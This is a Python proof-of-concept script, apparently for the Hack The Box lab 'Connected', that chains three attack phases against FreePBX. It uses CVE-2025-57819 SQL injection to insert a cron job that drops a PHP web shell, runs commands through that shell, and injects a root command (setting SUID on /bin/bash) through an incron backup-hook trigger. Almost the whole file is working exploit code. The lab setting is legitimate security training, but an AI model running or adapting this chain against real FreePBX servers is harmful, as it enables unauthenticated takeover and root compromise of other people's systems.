#!/usr/bin/env python3
"""Connected (HTB) proof of concept.

Three phases, in the order the chain uses them:

  exploit  CVE-2025-57819: unauthenticated stacked query in the FreePBX endpoint
           module, inserting a job that drops a web shell, then polling for it
  cmd      run a command through that web shell
  root     build a zlib+base64 trigger and hand it to the signed backup hook,
           which splices field 4 into a shell line executed as root

The target is addressed by IP while the Host header and TLS name stay on the
vhost, so no /etc/hosts edit is needed.

Authorized lab use only.

Examples
--------
python3 connected-poc.py exploit --target 10.10.10.10 --vhost connected.htb
python3 connected-poc.py cmd --target 10.10.10.10 --vhost connected.htb \
    --shell /this-is-an-ioc-not-actually-watchTowr-abc123.php --command id
python3 connected-poc.py root --target 10.10.10.10 --vhost connected.htb \
    --shell /this-is-an-ioc-not-actually-watchTowr-abc123.php
"""

import argparse
import base64
import json
import random
import socket
import ssl
import string
import sys
import time
import urllib.parse
import urllib.request
import zlib

SHELL_PREFIX = "this-is-an-ioc-not-actually-watchTowr-"


# --------------------------------------------------------------- transport


def pin_host(ip, name):
    """Resolve one hostname to the lab IP without touching /etc/hosts."""
    original = socket.getaddrinfo

    def getaddrinfo(host, *args, **kwargs):
        if host == name:
            host = ip
        return original(host, *args, **kwargs)

    socket.getaddrinfo = getaddrinfo


def build_opener():
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    return urllib.request.build_opener(urllib.request.HTTPSHandler(context=ctx))


def get(opener, url, timeout=25):
    try:
        with opener.open(url, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")
    except Exception as exc:  # noqa: BLE001 - lab script, surface the reason
        return 0, f"error: {exc}"


# ---------------------------------------------------------- phase: exploit

ENDPOINT = "/admin/ajax.php?module=FreePBX\\modules\\endpoint\\ajax&command=model&template=x&model=model&brand=x'"


def phase_exploit(args):
    opener = build_opener()
    suffix = "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(10))
    filename = f"{SHELL_PREFIX}{suffix}.php"

    php = "<?php system($_GET['cmd']); ?>"
    b64 = base64.b64encode(php.encode()).decode()
    command = f'echo "{b64}"|base64 -d >/var/www/html/{filename}'

    insert = (
        f" ;INSERT INTO cron_jobs (modulename,jobname,command,class,schedule,max_runtime,enabled,execution_order)"
        f" VALUES ('sysadmin','poc-{suffix}','{command}',NULL,'* * * * *',30,1,1) -- "
    )
    url = f"https://{args.vhost}{ENDPOINT}{insert}".replace(" ", "%20")

    print(f"[+] injecting, shell target /{filename}")
    status, _ = get(opener, url)
    print(f"[+] injection response: HTTP {status}")

    shell_url = f"https://{args.vhost}/{filename}"
    print("[+] waiting for the scheduler to write the file (up to 150s)")
    for _ in range(args.wait // 2):
        time.sleep(2)
        status, body = get(opener, f"{shell_url}?cmd=id", timeout=10)
        if status == 200 and body.strip():
            print(f"[+] shell live: {shell_url}")
            print(f"[+] {body.strip()}")
            print(f"\nUse it with: --shell /{filename}")
            return

    print("[-] not live yet. If the injection returned 200, re-check in a minute;")
    print("    otherwise confirm the FreePBX release is 16.0.40.7 or similar.")


# -------------------------------------------------------------- phase: cmd


def shell_url(args, command):
    base = f"https://{args.vhost}{args.shell}"
    return f"{base}?cmd={urllib.parse.quote(command)}"


def phase_cmd(args):
    opener = build_opener()
    status, body = get(opener, shell_url(args, args.command))
    print(f"HTTP {status}")
    print(body.strip())


# ------------------------------------------------------------- phase: root


def phase_root(args):
    """field 4 of the settings array is concatenated into a shell command."""
    opener = build_opener()

    settings = ["x", "1", "1", "/var/www/html", f"; {args.command}; :"]
    raw = json.dumps(settings).encode()
    blob = base64.b64encode(zlib.compress(raw)).decode().replace("/", "_")
    trigger = f"backup.perform-backup.{blob}"

    print(f"[+] payload field: ; {args.command}; :")
    print(f"[+] trigger name: {len(trigger)} chars")

    write = f"printf 'x' > /var/spool/asterisk/incron/{trigger}"
    status, body = get(opener, shell_url(args, write))
    print(f"[+] trigger written: HTTP {status}")

    time.sleep(args.delay)
    status, body = get(opener, shell_url(args, args.verify))
    print(f"[+] verify: HTTP {status}")
    print(body.strip())


# --------------------------------------------------------------------- main


def main():
    parser = argparse.ArgumentParser(description="Connected chain proof of concept")
    parser.add_argument("--target", required=True, help="lab host IP")
    parser.add_argument("--vhost", default="connected.htb", help="application hostname")
    sub = parser.add_subparsers(dest="phase", required=True)

    p1 = sub.add_parser("exploit", help="CVE-2025-57819 -> scheduled job -> web shell")
    p1.add_argument("--wait", type=int, default=150, help="seconds to poll for the shell")

    p2 = sub.add_parser("cmd", help="run a command through the web shell")
    p2.add_argument("--shell", required=True, help="path of the dropped PHP file")
    p2.add_argument("--command", default="id")

    p3 = sub.add_parser("root", help="signed hook argument injection")
    p3.add_argument("--shell", required=True)
    p3.add_argument("--command", default="chmod 4755 /bin/bash",
                    help="runs as root; avoid slashes only if the helper filters them")
    p3.add_argument("--verify", default="/bin/bash -p -c 'id; cat /root/root.txt'")
    p3.add_argument("--delay", type=int, default=6)

    args = parser.parse_args()
    pin_host(args.target, args.vhost)

    {"exploit": phase_exploit, "cmd": phase_cmd, "root": phase_root}[args.phase](args)


if __name__ == "__main__":
    sys.exit(main())